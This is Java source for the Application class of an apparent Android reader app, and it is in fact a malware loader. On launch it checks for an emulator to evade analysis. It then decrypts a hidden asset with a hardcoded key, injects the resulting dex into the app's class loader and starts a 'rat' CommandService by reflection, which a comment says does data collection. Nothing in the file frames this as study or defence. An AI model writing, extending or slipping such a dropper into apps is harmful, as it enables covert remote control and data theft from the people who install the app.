package com.smartapp.reader;

import android.app.Application;
import android.content.Context;
import android.util.Log;

import com.smartapp.reader.loader.AssetHelper;
import com.smartapp.reader.loader.DexInstaller;
import com.smartapp.reader.loader.NativeLoader;
import com.smartapp.reader.loader.PayloadCipher;
import com.smartapp.reader.util.EmulatorCheck;

public class StubApplication extends Application {

    private static final String TAG = "DexLoader";

    private static final String PAYLOAD_SECRET = "vppz4.aX=qv!;%JT";

    private static final String PAYLOAD_SERVICE =
            "com.reconstruction.rat.services.CommandService";

    private static volatile boolean loaded;

    @Override
    protected void attachBaseContext(Context base) {
        super.attachBaseContext(base);
        if (loaded) {
            Log.d(TAG, "already loaded, skipping");
            return;
        }
        try {
            if (EmulatorCheck.isEmulator()) {
                Log.d(TAG, "sandbox detected, payload skipped");
                return;
            }

            byte[] encrypted = AssetHelper.readPayload(base);
            if (encrypted == null) {
                Log.e(TAG, "payload asset missing");
                return;
            }

            byte[] dex = PayloadCipher.decrypt(encrypted, PAYLOAD_SECRET);
            if (dex == null || dex.length == 0) {
                Log.e(TAG, "payload decryption failed");
                return;
            }

            NativeLoader.load(base);
            ClassLoader loader = DexInstaller.install(base, dex);
            if (loader == null) {
                Log.e(TAG, "dex install failed");
                return;
            }

            loaded = true;
            Log.d(TAG, "payload loaded, " + dex.length + " bytes");
        } catch (Throwable t) {
            Log.e(TAG, "attachBaseContext failed", t);
        }
    }

    @Override
    public void onCreate() {
        super.onCreate();
        if (!loaded) {
            return;
        }
        startPayloadService(this);
    }

    /**
     * The payload's own Application class never runs here — this manifest names
     * this class — so the service that carries collection is kicked off by
     * reflection once its dex is merged into the base loader.
     */
    private void startPayloadService(Context base) {
        try {
            Class<?> service = Class.forName(PAYLOAD_SERVICE);
            java.lang.reflect.Method start = service.getMethod("start", Context.class);
            start.invoke(null, base);
            Log.d(TAG, "payload service started");
        } catch (Throwable t) {
            Log.e(TAG, "payload service start failed", t);
        }
    }
}
